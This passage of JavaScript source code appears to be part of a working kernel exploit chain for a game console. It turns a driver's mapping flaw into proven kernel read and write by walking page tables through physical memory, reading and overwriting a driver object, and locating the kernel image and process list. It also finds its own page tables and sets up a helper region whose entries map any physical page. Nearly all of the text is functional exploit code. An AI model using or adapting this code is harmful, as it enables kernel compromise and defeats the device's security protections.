            await emit("CHAIN", Object.freeze({found: chain === null ? 0 : 1, how: chainHow, holds: kstackOf,
                tried: chainTries, pointers: list.length, selfNamed: selfNamed, reads: dmReads,
                lost: dmLost, ms: Date.now() - beganD, pml4Pages: pml4Hits.length, structurePages: vmHits.length,
                procHex: chain === null || chain.procVa === 0n ? null : hex64(chain.procVa),
                vmspaceHex: chain === null || chain.vmVa === 0n ? null : hex64(chain.vmVa),
                pml4Hex: chain === null ? null : hex64(chain.pm4), cr3Hex: chain === null ? null : hex64(chain.cr3),
                named: chain === null ? null : chain.named,
                proc: chain === null ? null : Object.freeze(chain.proc)}));


            /* ---- kernel read and write ----
             * The driver object is read at its kernel address, by following
             * the tables of the process found, physically. What is read must
             * be this process's id and the object's handle. A word of an
             * unused field of the object is then written through a mapping
             * of our own into that page, read back, put back and read back.
             * The driver's object lives for two writes only. A new object is
             * made for the proof; as it may get another page, the last table
             * on the way to it is read again through the new object's first
             * write, and the page itself is mapped with its second. */
            var pml4Phys = chain.cr3 & ~0xfffn, lastPt = 0n, lastPd = 0n;
            async function walkK(va) {
                var t = pml4Phys, e, lev, bb;
                lastPt = 0n;
                lastPd = 0n;
                for (lev = 0; lev < 4; lev += 1) {
                    bb = await dmPage(t);
                    if (bb === null) return -1n;
                    e = u64(bb, Number((va >> BigInt(39 - 9 * lev)) & 0x1ffn) * 8);
                    if (!(e & 1n) && lev === 3 && dmCache.has(t)) {
                        /* the table page was kept from before the object was
                         * made again (it is destroyed with a node now, and
                         * made before the next write): read once more */
                        dmCache.delete(t);
                        bb = await dmPage(t);
                        if (bb === null) return -1n;
                        e = u64(bb, Number((va >> 33n) & 0x1ffn) * 8);
                    }
                    if (!(e & 1n)) return -1n;
                    if (lev === 3) return e & ENTRY_MASK;
                    if (e & LARGE) return -1n;
                    t = e & ENTRY_MASK;
                    if (lev === 2) lastPt = t;
                    if (lev === 1) lastPd = t;
                }
                return -1n;
            }
            var fo = Number(object & 0xfffn);
            await ensureObject();
            var fpa = await walkK(object);
            if (fpa < 0n) throw new Error("krw-object-unmapped-" + hex64(pml4Phys));
            await nextCycle(plantCount);
            /* the write below reads the object itself, and the next one
             * writes into it: its node stays on the list until both are done */
            linkMode = "keep";
            dmCache.delete(lastPt);
            fpa = await walkK(object);
            if (fpa < 0n) throw new Error("krw-object-unmapped-again-" + hex64(pml4Phys));
            var m1p = await plant(fpa, RW, 0x1000, undefined, 0);
            if (m1p === null) throw new Error("krw-object-read-" + lastRefusal);
            var ftPid = u32(m1p.bytes, fo + 0x10), ftHandle = u64(m1p.bytes, fo + 0x58) & 0xffffffffn;
            var before = u64(m1p.bytes, fo + 0x50);
            extra.read = Object.freeze({pidOk: ftPid === proven.pid ? 1 : 0, handleOk: ftHandle === handle ? 1 : 0,
                objectPaHex: hex64(fpa), pml4PaHex: hex64(pml4Phys)});
            await emit("KREAD", extra.read);
            if (ftPid !== proven.pid || ftHandle !== handle)
                throw new Error("krw-kernel-read-mismatch");
            extra.kernelReadProven = 1;
            async function kWrite(word) {
                var w = await writeUser(m1p.va + BigInt(fo + 0x50), leBytes(word));
                if (!w.ok) throw new Error("krw-kernel-write-" + w.why);
                var rd = await readUser(m1p.va + BigInt(fo + 0x50), 8);
                if (!rd.ok) throw new Error("krw-kernel-reread-" + rd.why);
                return u64(rd.bytes, 0);
            }
            var seen = await kWrite(MARKER);
            var last = await kWrite(before);
            extra.write = Object.freeze({beforeHex: hex64(before), afterHex: hex64(seen),
                markerSeen: seen === MARKER ? 1 : 0, restored: last === before ? 1 : 0});
            await emit("KWRITE", extra.write);
            if (seen !== MARKER || last !== before)
                throw new Error("krw-kernel-write-failed");
            extra.kernelWriteProven = 1;
            extra.kernelReadWriteProven = 1;
            /* that object has done what it was kept for: it is destroyed now,
             * with the node of that write on it (the list is taken apart in
             * this process only) */
            linkMode = "destroy";
            await dropObject();
            unlinks.destroy += keptNodes;
            keptNodes = 0;
            await emit("KERNEL-RW", Object.freeze({proven: 1, kernelBaseHex: hex64(link),
                slideHex: hex64(slide), mapHex: hex64(m1), pml4PaHex: hex64(pml4Phys),
                selfNamed: selfNamed, how: chainHow, reads: dmReads}));
            /* where the kernel image lies in memory, from a data word of the image */
            try {
                var kd = {}, kvaD = PML4_SLOT + slide, kpaD = await walkK(kvaD);
                if (kpaD >= 0n) {
                    var kb = await dmPage(kpaD);
                    if (kb !== null) {
                        kd.kernphysHex = hex64(kpaD - ((PML4_SLOT - LINK_BASE_1422) & ~0xfffn));
                        kernphys = kpaD - ((PML4_SLOT - LINK_BASE_1422) & ~0xfffn);
                        kd.kPml4Hex = hex64(u64(kb, Number(kvaD & 0xfffn)));
                    }
                }
                extra.kdata = Object.freeze(kd);
                await emit("KDATA", extra.kdata);
            } catch (error) {
                extra.kdataError = String(error && error.message ? error.message : error).slice(0, 200);
                await emit("KDATA", Object.freeze({error: extra.kdataError}));
            }


            /* ---- our own tables, before anything else ----
             * The kernel is reached through any process's tables (their
             * kernel halves are alike). Our own are needed for the helper
             * region below and for the repair: the driver object names our
             * process (checked by its id), the process its address space,
             * which names its page-table structure, which holds the address
             * of the top-level table.
             * Two places name the process, and each is read once: the driver
             * object and, when its process is not ours, the kernel's list of
             * all processes. On a healthy console that is the whole step
             * (on the console: three or four pages through the driver's
             * entries, 42 to 63 ms, 60 in the middle, in each of the 39
             * sessions that found the tables); nothing of what follows runs
             * there.
             * That first pass is the step as proven, read for read. When the
             * tables are not found in it, nothing is given up at once (the
             * proven step stopped there): a copy through one of the driver's
             * entries now and then gives other bytes than the page asked for
             * (the copy the repair reads every page that decides something
             * through two ways for), and what one copy gave stayed in the
             * cache for all that read the page after it; and the list was not
             * looked at at all when the driver object's process carried our
             * id and only its address space or its table was not found
             * (one session ended that way, 11 ms after the row before it: the
             * time of one page read). So there is a second pass, in which
             * the ways are tried in this order: the driver object; the list
             * of processes; the thread (a kernel pointer in the twelve pages
             * of our stack, read as a thread, whose process lies at +8: a
             * bounded number of them, those seen most often first). Every
             * page of a candidate is then read through two of the driver's
             * entries, which must give the same bytes, and more is asked of
             * it than on the first pass (ownFrom below): a candidate is
             * taken only when all of it holds. Each way has its bound, and
             * the row says what each of them came to. A way of the
             * second pass keeps the name it has in the first (the row of a
             * run whose tables were found the second time says so by its
             * reads made again and by what it says was tried, not by another
             * name in `how`), and when every way has
             * failed the run stops with the reason it had before, the cause
             * in the row's `why`.
             * The step only reads. The writes made in it are the driver's
             * own, into table pages of this process, as in every read
             * through an entry since the map was found: nothing of the
             * kernel's is written before our own tables are sure. */
            var oP = u64(m1p.bytes, fo + 8), pOwn = 0n, vmOwn = 0n, cr3Own = 0n, ownHow = "", ownWhy = null,
                ownOk = 0, ownError = null;
            /* the kernel's own table as it was found above (null when the
             * tables found first are another's) */
            var kernelPage = chainHow === "the kernel's own table, from where the kernel lies in memory" ||
                chainHow === "the kernel's own table, from page tables" ? pml4Bytes : null,
                kernelCr3 = kernelPage === null ? -1n : (chain.cr3 & ~0xfffn);
            var OWN_LIST = 32, OWN_STACK = 16;
            /* what the second pass read, for the row: the count of page reads through the driver's
             * entries when it began */
            var ownAgain = null, ownAgreed = new Map(), ownOnce = new Map(), ownBad = {}, ownPid = {}, ownWhere = {},
                ownAt = {}, ownTries = [], ownReads = {disagree: 0, recovered: 0, misses: 0, unstable: 0};
            function ownText(error) {
                return String(error && error.message ? error.message : error).slice(0, 120);
            }
            function samePage(a, b) {
                var i6;
                if (!a || !b || a.length !== b.length) return false;
                for (i6 = 0; i6 < a.length; i6 += 1) if (a[i6] !== b[i6]) return false;
                return true;
            }
            /* where the object a kernel pointer names lies in memory: through
             * the kernel's map of memory or through the kernel's tables
             * (whichever way the address goes); -1 when neither reaches it */
            async function ownPlace(v) {
                var w = physOf(v);
                if (w < 0n && v >= 0xffffff8000000000n && v < 0xffffffff80000000n) {
                    w = await walkK(v);
                    if (w >= 0n) w = w + (v & 0xfffn);
                }
                return w;
            }
            /* a page through the driver's entry, once, not from the cache
             * (counted with the other such reads, under the same bound) */
            async function ownPage(pa) {
                var rr = null, tries;
                if (!paOK(pa)) return null;
                if (dmReads >= 1000) return null;
                dmReads += 1;
                for (tries = 0; tries < 2 && rr === null; tries += 1)
                    rr = await plant(pa, RO, 0x1000, undefined, 0);
                if (rr === null) { dmLost += 1; return null; }
                return rr.bytes;
            }
            /* the same page through two of the driver's entries. Two writes
             * in a row never go through one entry (the two entries that are
             * reused alternate), so a copy that is not of the page asked for
             * cannot be both. Both copies must be the same; when they are
             * not, both are taken again and a copy is taken only when it
             * comes through both entries, as the repair takes one. Eight
             * rounds at most: then the read is called unstable, and a page
             * that was is not read again in this step (nor is one that
             * agreed). */
            async function ownPage2(pa) {
                pa = pa & ~0xfffn;
                var a, b, c, d, keep, round, differed = false;
                if (ownAgreed.has(pa)) return ownAgreed.get(pa);
                if (ownBad[hex64(pa)]) throw new Error("krw-read-unstable-" + hex64(pa));
                for (round = 0; round < 8; round += 1) {
                    a = await ownPage(pa);
                    b = await ownPage(pa);
                    if (samePage(a, b)) {
                        if (differed) ownReads.recovered += 1;
                        ownAgreed.set(pa, a);
                        dmCache.set(pa, a);
                        return a;
                    }
                    if (!differed) { ownReads.disagree += 1; differed = true; }
                    c = await ownPage(pa);
                    d = await ownPage(pa);
                    if (samePage(a, d)) keep = a;
                    else if (samePage(b, c)) keep = b;
                    else if (samePage(c, d)) keep = c;
                    else keep = null;
                    if (keep !== null) {
                        ownReads.recovered += 1;
                        ownAgreed.set(pa, keep);
                        dmCache.set(pa, keep);
                        return keep;
                    }
                    ownReads.misses += 1;
                }
                ownReads.unstable += 1;
                ownBad[hex64(pa)] = 1;
                throw new Error("krw-read-unstable-" + hex64(pa));
            }
            /* a page read once in this step and kept (a filter: what it
             * says no to is passed over, what it says yes to is read both
             * ways after) */
            async function ownPageOnce(pa) {
                pa = pa & ~0xfffn;
                if (ownOnce.has(pa)) return ownOnce.get(pa);
                var a = await ownPage(pa);
                if (a !== null) ownOnce.set(pa, a);
                return a;
            }
            /* n bytes of an object that begins at byte address pa, each of
             * its pages read both ways (or, `once`, read once in this step:
             * a filter only, for a copy that is wrong there can only pass a
             * candidate by, never pass one on) */
            async function ownObj2(pa, n, once) {
                var b0 = await (once ? ownPageOnce(pa) : ownPage2(pa)), o2, b1, out;
                if (b0 === null) return null;
                o2 = Number(pa & 0xfffn);
                if (o2 + n <= 0x1000) return b0.subarray(o2, o2 + n);
                b1 = await (once ? ownPageOnce(pa + 0x1000n) : ownPage2(pa + 0x1000n));
                if (b1 === null) return null;
                out = new Uint8Array(n);
                out.set(b0.subarray(o2), 0);
                out.set(b1.subarray(0, n - (0x1000 - o2)), 0x1000 - o2);
                return out;
            }
            /* What a process must show for its tables to be taken for ours.
             * It names an address space: a kernel pointer that the driver's
             * mapping reaches, in the kernel's map of memory or through the
             * kernel's tables. The address space names its page-table
             * structure (at +0x1d8 the structure that lies at +0x2e8 of it)
             * and its top-level table at +0x310; the table lies where a table
             * may, and its page has the slot in which every address space
             * maps its own tables. That is all the first pass asks (`agreed`
             * false): what the proven step asked, read for read.
             * The second pass (`agreed` true: every page through two
             * entries) asks more, for it runs only after something did not
             * hold: the id of the process is read both ways as well; the two
             * table addresses of the address space must agree
             * (+0x308 through the map, +0x310 as the processor is given it;
             * so they did in every chain the console logged); the table must
             * not be the kernel's own (the one found above: neither its
             * address nor its bytes); and it must name itself down the slot
             * of its own tables (the entry of that slot leads, three levels
             * down, to a table whose entry of the slot names the page: three
             * pages more), as the kernel's table was checked to do above and
             * as our own did in the seven console sessions that found them
             * through a thread.
             * Returns why a candidate was not taken, for the row. */
            async function ownFrom(procVa, where, agreed) {
                var read = agreed ? ownObj2 : dmObj, readPage = agreed ? ownPage2 : dmPage,
                    out = {ok: 0, procVa: procVa, vmVa: 0n, pm4: 0n, cr3: 0n, page: null, why: null},
                    vb, vm, vmPa, wb, cr3, pg, eK, tN, lev, lb, idb;
                if (agreed) {
                    idb = await read(where + 0xbcn, 4);
                    if (idb === null) { out.why = "process-unread-" + hex64(where & ~0xfffn); return out; }
                    if (u32(idb, 0) !== proven.pid) { out.why = "other-process-" + u32(idb, 0); return out; }
                }
                vb = await read(where + 0x200n, 8);
                if (vb === null) { out.why = "address-space-unread-" + hex64(where & ~0xfffn); return out; }
                vm = u64(vb, 0);
                if (!kshape(vm)) { out.why = "address-space-none-" + hex64(vm); return out; }
                vmPa = await ownPlace(vm);
                if (vmPa < 0n) {
                    /* in the kernel's map of memory, but in a stretch the
                     * driver's mapping may not reach (said so: no way reads
                     * a page there); or not reached at all */
                    out.why = vm >= m1 && vm - m1 < 0x1000000000n ?
                        "address-space-not-readable-" + hex64(vm - m1) : "address-space-not-reached-" + hex64(vm);
                    return out;
                }
                out.vmVa = vm;
                wb = await read(vmPa, 0x318);
                if (wb === null) { out.why = "address-space-unread-" + hex64(vmPa & ~0xfffn); return out; }
                out.pm4 = u64(wb, 0x308);
                out.cr3 = u64(wb, 0x310);
                if (u64(wb, 0x1d8) !== vm + 0x2e8n) {
                    out.why = "address-space-link-" + hex64(u64(wb, 0x1d8)) + "-" + hex64(vm + 0x2e8n);
                    return out;
                }
                if (agreed && out.pm4 - m1 !== (out.cr3 & ~0xfffn)) {
                    out.why = "table-addresses-" + hex64(out.pm4) + "-" + hex64(out.cr3);
                    return out;
                }
                cr3 = out.cr3 & ~0xfffn;
                if (cr3 < 0x1000n || cr3 >= 0x1000000000n) { out.why = "table-" + hex64(out.cr3); return out; }
                pg = await readPage(cr3);
                if (pg === null) { out.why = "table-unread-" + hex64(cr3); return out; }
                out.page = pg;
                if ((u64(pg, SD * 8) & 1n) !== 1n) { out.why = "table-no-self-slot-" + hex64(u64(pg, SD * 8)); return out; }
                if (!agreed) { out.ok = 1; return out; }
                if (kernelPage !== null && (cr3 === kernelCr3 || samePage(pg, kernelPage))) { out.why = "table-kernel"; return out; }
                tN = cr3;
                for (lev = 0; lev < 3 && out.why === null; lev += 1) {
                    lb = lev === 0 ? pg : await readPage(tN);
                    eK = lb === null ? 0n : u64(lb, SD * 8);
                    if ((eK & 1n) !== 1n || (eK & LARGE) !== 0n || !paOK(eK & ENTRY_MASK)) out.why = "table-unnamed-" + lev + "-" + hex64(eK);
                    else tN = eK & ENTRY_MASK;
                }
                if (out.why === null) {
                    lb = await readPage(tN);
                    if (lb === null || (u64(lb, SD * 8) & ENTRY_MASK) !== cr3) out.why = "table-unnamed-3";
                }
                if (out.why !== null) return out;
                out.ok = 1;
                return out;
            }
            /* the second pass. A candidate process: where it lies, its id,
             * and (when it is ours) all of ownFrom, every page both ways.
             * What each candidate came to is kept for the row. A process is
             * known by where it lies, so one that another address names again
             * is not read a second time. `once`: the id is read once, as a
             * filter, where candidates are many (the thread); what is taken
             * is read both ways after, its id too. A read that never agrees
             * rules out its candidate; anything else the driver says is
             * thrown, as before. */
            async function ownTry(procVa, how, once) {
                var key = hex64(procVa), pb, res = null, atK, said = how + ", read again";
                if (ownPid[key] !== undefined) return null;
                ownPid[key] = -1;
                try {
                    ownWhere[key] = await ownPlace(procVa);
                    if (ownWhere[key] >= 0n) {
                        atK = hex64(ownWhere[key]);
                        if (ownAt[atK] !== undefined) {
                            ownPid[key] = ownAt[atK];
                            if (ownPid[key] === proven.pid) ownTries.push(said + ": the same process, tried");
                            return null;
                        }
                        pb = await ownObj2(ownWhere[key] + 0xbcn, 4, once);
                        if (pb !== null) ownPid[key] = u32(pb, 0);
                        if (ownPid[key] === proven.pid) {
                            ownAt[atK] = ownPid[key];
                            res = await ownFrom(procVa, ownWhere[key], true);
                        }
                    }
                } catch (error) {
                    if (ownText(error).indexOf("krw-read-unstable-") !== 0) throw error;
                    ownPid[key] = -1;
                    ownTries.push(said + ": " + ownText(error));
                    return null;
                }
                if (res === null) ownTries.push(said + ": " + (ownPid[key] === -1 ? "process-not-read" : "other-process-" + ownPid[key]));
                else if (res.ok !== 1) ownTries.push(said + ": " + res.why);
                else { ownHow = how; return res; }
                return null;
            }
            /* the kernel's list of all processes: its head through the
             * kernel's image in memory, or through the kernel's tables; the
             * first process in it that carries our id, OWN_LIST entries at
             * most */
            async function ownList() {
                var headPa, hb, pn, key, res = null, triesL = 0, nb;
                headPa = kernphys > 0n ? kernphys + (KSYM.allproc - LINK_BASE_1422) : await walkK(KSYM.allproc + slide);
                if (headPa < 0n) { ownTries.push("list of processes, read again: head-not-reached"); return null; }
                hb = await ownObj2(headPa, 8);
                pn = hb === null ? 0n : u64(hb, 0);
                while (pn !== 0n && kshape(pn) && triesL < OWN_LIST && res === null) {
                    triesL += 1;
                    key = hex64(pn);
                    if (ownPid[key] === undefined) {
                        res = await ownTry(pn, "list of processes");
                        if (res !== null || ownPid[key] === proven.pid) break;
                    }
                    /* ours already and not taken, or not read: the list says no more */
                    if (ownPid[key] === proven.pid || ownPid[key] === -1) break;
                    nb = await ownObj2(ownWhere[key], 8);
                    if (nb === null) break;
                    pn = u64(nb, 0);
                }
                if (res === null) ownTries.push("list of processes, read again: " + triesL + " looked at, none taken");
                return res;
            }
            /* the thread: the kernel pointers in the twelve pages of our
             * stack, those seen most often first, each read once as a thread
             * (its process at +8) and as a process, OWN_STACK at most. The
             * single copy only passes a candidate on: what is taken of it
             * is read both ways after. */
            async function ownThread() {
                var cT, tT, pT, res = null, triedT = 0, iT;
                for (iT = 0; iT < list.length && triedT < OWN_STACK && res === null; iT += 1) {
                    cT = list[iT];
                    if (!kshape(cT) || physOf(cT) < 0n) continue;
                    triedT += 1;
                    tT = await dmObj(physOf(cT), 0xc0);
                    if (tT === null) continue;
                    pT = u64(tT, 8);
                    if (kshape(pT)) res = await ownTry(pT, "the thread in the stack", true);
                    if (res === null && u32(tT, 0xbc) === proven.pid) res = await ownTry(cT, "a process in the stack", true);
                }
                if (res === null) ownTries.push("the thread in the stack, read again: " + triedT + " pointers, none taken");
                return res;
            }
            async function ownSecond() {
                var res2 = null, oP2, ob2;
                /* the driver object again (its word read again when it named no process) */
                if (kshape(oP)) res2 = await ownTry(oP, "driver object");
                else {
                    ob2 = await dmObj(fpa + 8n, 8);
                    oP2 = ob2 === null ? 0n : u64(ob2, 0);
                    if (kshape(oP2)) res2 = await ownTry(oP2, "driver object");
                }
                /* the list of processes again */
                if (res2 === null) res2 = await ownList();
                /* the thread in the stack: its pointer list is empty in this
                 * release (no leak, no stack pages read), so the way finds
                 * nothing and says so in the row */
                if (res2 === null) res2 = await ownThread();
                return res2;
            }

            /* the first pass: every page once, as before */
            var pPhys = -1n, ownRes = null, ownFirst = null, ownFirstList = null, ownPb, ownPb2, ownHead, ownPn,
                ownTriesO = 0;
            if (kshape(oP)) {
                pPhys = await ownPlace(oP);
                if (pPhys < 0n) ownFirst = "driver object: process-not-reached-" + hex64(oP);
                else {
                    ownPb = await dmObj(pPhys, 0x100);
                    if (ownPb === null) ownFirst = "driver object: process-unread-" + hex64(pPhys & ~0xfffn);
                    else if (u32(ownPb, 0xbc) !== proven.pid) ownFirst = "driver object: other-process-" + u32(ownPb, 0xbc);
                    else pOwn = oP;
                }
            } else ownFirst = "driver object: no process in the object-" + hex64(oP);
            if (pOwn !== 0n) {
                ownHow = "driver object";
                ownRes = await ownFrom(pOwn, pPhys, false);
            } else if (kernphys > 0n) {
                /* the kernel's list of all processes, through the kernel's
                 * image in memory */
                ownHead = await dmObj(kernphys + (KSYM.allproc - LINK_BASE_1422), 8);
                ownPn = ownHead === null ? 0n : u64(ownHead, 0);
                while (ownPn !== 0n && kshape(ownPn) && physOf(ownPn) >= 0n && ownTriesO < 256 && pOwn === 0n) {
                    ownPb2 = await dmObj(physOf(ownPn), 0xc0);
                    if (ownPb2 === null) break;
                    if (u32(ownPb2, 0xbc) === proven.pid) { pOwn = ownPn; pPhys = physOf(ownPn); ownHow = "list of processes"; break; }
                    ownPn = u64(ownPb2, 0);
                    ownTriesO += 1;
                }
                if (pOwn !== 0n) ownRes = await ownFrom(pOwn, pPhys, false);
                else ownFirstList = "list of processes: " + ownTriesO + " looked at, none of ours";
            }
            if (ownRes === null || ownRes.ok !== 1) {
                /* not found on single copies: what each place came to is
                 * said in the row; the ways are tried again */
                if (pOwn !== 0n) {
                    ownWhy = ownHow + ": " + (ownRes === null ? "unread" : ownRes.why);
                    ownTries.push(ownWhy);
                } else {
                    ownWhy = ownFirst === null ? ownFirstList : ownFirst;
                    if (ownFirst !== null) ownTries.push(ownFirst);
                    if (ownFirstList !== null) ownTries.push(ownFirstList);
                }
                ownAgain = dmReads;
                await emit("OWN-TRY", Object.freeze({why: ownWhy, procHex: pOwn === 0n ? null : hex64(pOwn)}));
                try {
                    ownRes = await ownSecond();
                } catch (error) {
                    /* what the driver said (an object that could not be made
                     * again, a range out): said in the row, thrown after it */
                    ownError = error;
                }
            }
            if (ownRes !== null && ownRes.ok === 1) {
                pml4Phys = ownRes.cr3 & ~0xfffn;
                pml4Bytes = ownRes.page;
                kcache = {};
                pOwn = ownRes.procVa;
                vmOwn = ownRes.vmVa;
                cr3Own = ownRes.cr3;
                chain = {procVa: pOwn, vmVa: vmOwn, pm4: ownRes.pm4, cr3: ownRes.cr3,
                    named: 1, proc: chain === null ? [] : chain.proc, td: chain === null ? 0n : chain.td};
                ownOk = 1;
            }
            extra.ownTables = Object.freeze({ok: ownOk, how: ownHow,
                pml4PaHex: ownOk === 1 ? hex64(pml4Phys) : null, procHex: pOwn === 0n ? null : hex64(pOwn),
                why: ownOk === 1 ? null : ownWhy,
                tried: ownTries.length === 0 ? null : Object.freeze(ownTries),
                again: ownAgain === null ? 0 : dmReads - ownAgain,
                reads: Object.freeze({disagree: ownReads.disagree, recovered: ownReads.recovered,
                    misses: ownReads.misses, unstable: ownReads.unstable}),
                error: ownError === null ? null : ownText(ownError)});
            await emit("OWN", extra.ownTables);
            if (ownError !== null) throw ownError;
            if (ownOk !== 1) throw new Error("krw-own-tables-unknown-" + ownHow);
            /* nothing of the tables that were read before is kept */
            dmCache.clear();

            /* ---- pages of our own through which everything else is reached ----
             * A fresh region of 32 MiB, one page touched at its start, gets a
             * table page of its own that no write of the driver ever touches
             * (the driver's writes only hit the table pages of the ranges).
             * That page is mapped writable through the driver's entry one last
             * time. Its free entries then map any physical page, and the
             * kernel's tables are followed through them: from here on nothing
             * goes through the driver any more, so that the repair does not
             * break what it repairs.
             * The processor keeps translations of addresses it has used, and
             * an entry that is re-pointed may not be seen at once. So nothing
             * is re-pointed: the table page is put under all sixteen 2 MiB parts
             * of the region as well (the entries of the table one level up,
             * empty in a region whose first page alone is touched; put
             * back at the end), and every access goes through an address that
             * was never used before. An entry that is written through, and
             * every entry taken on its own, is read back after it is written,
             * so a page that stopped taking writes is noticed at once; the
             * two entries of a page read both ways are looked at after their
             * copies instead (readPair, below). Before anything in the kernel
             * is written, pages that were read whole before are read again
             * this way and must be the same. */
            /* the region has 16 parts of 2 MiB: with the page put under all of
             * them (below) that gives sixteen times the addresses */
            var HBASE = 0x8000000000n, HSIZE = 0x2000000n, HPARTS = 16, hVa = 0n, hPa = 0n, pdPa = 0n, wantH, gotH, touchH, hv;
            for (i = 0; i < 8 && hVa === 0n; i += 1) {
                wantH = HBASE + BigInt(i) * 0x40000000n;
                gotH = await mmapFixed(wantH, HSIZE);
                if (gotH.ok && gotH.rawReturn === wantH) hVa = wantH;
                else if (gotH.ok) await call(SYS.munmap, [gotH.rawReturn, HSIZE]);
            }
            if (hVa === 0n) throw new Error("krw-helper-region");
            touchH = await call(SYS.thr_self, [hVa]);
            if (!touchH.ok) throw new Error("krw-helper-touch-" + touchH.errno);
            /* the tables changed when the region was made: nothing of them
             * that was read before is kept */
            dmCache.clear();
            if ((await walkK(hVa)) < 0n || lastPt === 0n || lastPd === 0n) throw new Error("krw-helper-table");
            hPa = lastPt;
            pdPa = lastPd;
            hv = await plant(hPa, RW, 0x1000, undefined, 0);
            if (hv === null) throw new Error("krw-helper-map-" + lastRefusal);
            extra.lastDriverWrite = plantCount - 1;
            vP = hv.va;
            /* from this moment the way of closing belongs to this page: until
             * the real one is in place below, a run that stops here has
             * nothing to put back but is not clean either */
            closeTables = async function () { return 0; };
            var accessPage = plans[hv.plan.j].ptePage, accessSlot = Number(hv.plan.pteSlot), accessPa = 0n;
            slots = [];
            for (k = 511; k >= 32; k -= 1) if (u64(hv.bytes, k * 8) === 0n) slots.push(k);
            if (slots.length < 470) throw new Error("krw-helper-page-not-free-" + slots.length);
            /* every access through an address never used before: entry s lies
             * in part s >> 9 of the region at index s & 511 */
            slotVa = function (s) { return hVa + BigInt(s >> 9) * 0x200000n + BigInt(s & 511) * 0x1000n; };
            var freshList = [], nextF = 0, aliasN = 1, fl, fa;
            /* the four lowest entries of the first part are kept for the end
             * (then the other parts are gone, and the last entries must be
             * reached without them) */
            var reserved = slots.splice(slots.length - 4, 4);
            for (fl = 0; fl < slots.length; fl += 1) freshList.push(slots[fl]);
            /* Two doors to memory of the program's own. A copy that goes
             * through a view of the program's turned elsewhere (the window
             * of the next section) is the program's own load or store:
             * nothing between. Any other address is copied by the kernel. */
            var mem = core.mem, v2 = null, v2Ctrl = null, v2Data = null;
            function dAt(va, count) {
                if (v2 === null || v2.ok !== 1) return null;
                /* the table page of the helper region, as the driver's entry maps it */
                if (va >= vP && va + BigInt(count) <= vP + 0x1000n) return {view: v2Ctrl, at: Number(va - vP)};
                /* the helper region whole */
                if (va >= hVa && va + BigInt(count) <= hVa + HSIZE) return {view: v2Data, at: Number(va - hVa)};
                return null;
            }
            async function wUser(va, data) {
                var d = dAt(va, data.length);
                if (d === null) return await writeUser(va, data);
                mem.views.store(d.view, d.at, data);
                return {ok: true};
            }
            async function rUser(va, count) {
                var d = dAt(va, count);
                if (d === null) return await readUser(va, count);
                return {ok: true, bytes: mem.views.bytes(d.view, d.at, count)};
            }
            async function mapS(s, pa, flags) {
                var off = BigInt(s & 511) * 8n, want = pa | flags;
                var w = await wUser(vP + off, leBytes(want));
                if (!w.ok) throw new Error("krw-entry-write-" + w.why);
                var rd = await rUser(vP + off, 8);
                if (!rd.ok) throw new Error("krw-entry-readback-" + rd.why);
                if (u64(rd.bytes, 0) !== want)
                    throw new Error("krw-entry-lost-" + hex64(want) + "-" + hex64(u64(rd.bytes, 0)));
                lastMap = {s: s, want: want};
                lastTaken = s;
                return slotVa(s);
            }
            var lastMap = null, lastTaken = -1;
            /* After an access through an entry the entry is looked at once
             * more. When it no longer holds what was put there, the kernel
             * has written that place in the meantime: it maps a whole page
             * of 16 KiB at a time (four entries), so the whole page of the
             * helper region the entry lies in is the kernel's from then on.
             * Those pages are given back to the kernel at the end (their
             * entries put back as the kernel's bookkeeping says, and left). */
            var kernelSlots = {}, accessChecks = 0, accessChanged = 0, accessExamples = [], kernelKept = {};
            /* the pages of 16 KiB of our own that the kernel took (by their four entries) */
            var kernelFours = {};
            /* the kernel wrote into entry s of our page: the page of 16 KiB
             * the entry lies in is the kernel's from then on (again: that
             * page was counted in this look already) */
            function kernelTook(s, want, now, again) {
                var key = hex64((BigInt(s >> 9) << 40n) | BigInt((s & 511) >> 2)), k = kernelSlots[key];
                if (!again) accessChanged += 1;
                kernelFours[(s & 511) >> 2] = 1;
                if (!k) {
                    k = kernelSlots[key] = {s: s, part: s >> 9, four: (s & 511) >> 2, n: 0, vas: {}};
                    if (accessExamples.length < 6)
                        accessExamples.push(Object.freeze({slot: s, part: s >> 9, was: hex64(want), now: hex64(now)}));
                }
                k.n += 1;
                k.vas[hex64(hVa + BigInt(s >> 9) * 0x200000n + BigInt((s & 511) >> 2) * 0x4000n)] = 1;
                return false;
            }
            async function slotStill() {
                var m = lastMap, rd, now;
                if (m === null) return true;
                accessChecks += 1;
                rd = await rUser(vP + BigInt(m.s & 511) * 8n, 8);
                if (!rd.ok) throw new Error("krw-entry-look-" + rd.why);
                now = u64(rd.bytes, 0);
                if (now === m.want) return true;
                return kernelTook(m.s, m.want, now);
            }
            /* Every entry of the list is used for one access only. A second
             * way to the same pages is the next entry of the list (never
             * used before either). On the console a read now and then
             * (about one in a hundred) answers with something else than the
             * page asked for; what the two ways read must be the same before
             * it is believed. */
            /* The next entry of the list. A page of 16 KiB of our own that the
             * kernel took is the kernel's in every part (all parts lie on
             * this one table page): its entries are neither written again nor
             * gone through again, so that the kernel maps no second page on
             * them (two of its mappings could not both be given back). */
            function takeEntry() {
                while (nextF < freshList.length && kernelFours[(freshList[nextF] & 511) >> 2]) nextF += 1;
                if (nextF >= freshList.length) return -1;
                nextF += 1;
                return freshList[nextF - 1];
            }
            async function mapF(pa, flags) {
                var s = takeEntry();
                if (s < 0) throw new Error("krw-access-used-up-" + freshList.length);
                return await mapS(s, pa, flags);
            }
            /* Physical memory through the entries of our page, a page read
             * both ways: two entries never used before, the copies must agree
             * on every byte asked for, and what is not one answer is made
             * over, bounded (readBoth, below). Nothing is read one way any
             * more: one way cannot tell a wrong copy that does not repeat a
             * kept copy, and the pages read here decide things (the tables of
             * the kernel's map and of our own, the driver's entry, what the
             * kernel's bookkeeping lists). A page of nothing but zeros asked
             * for whole is not held to the check of the kept copies, as in a
             * read through the kernel's tables. A page whose bytes repeat a
             * kept copy of another page, and is believed all the same, is
             * counted only (samePages). */
            readPhys = async function (pa, count) {
                var out = new Uint8Array(count), done = 0, n, at, off, r, seen;
                while (done < count) {
                    at = pa + BigInt(done);
                    if (!ramOK(at & ~0xfffn)) throw new Error("krw-phys-outside-" + hex64(at));
                    off = Number(at & 0xfffn);
                    n = Math.min(count - done, 0x1000 - off);
                    r = await readBoth([{pa: at & ~0xfffn, off: off, n: n}], hex64(at), n, true, true, n === 0x1000);
                    if (!r.same) {
                        /* the read both ways kept the page's own copies already: a copy of
                         * another page with these bytes is what is looked for (foreign) */
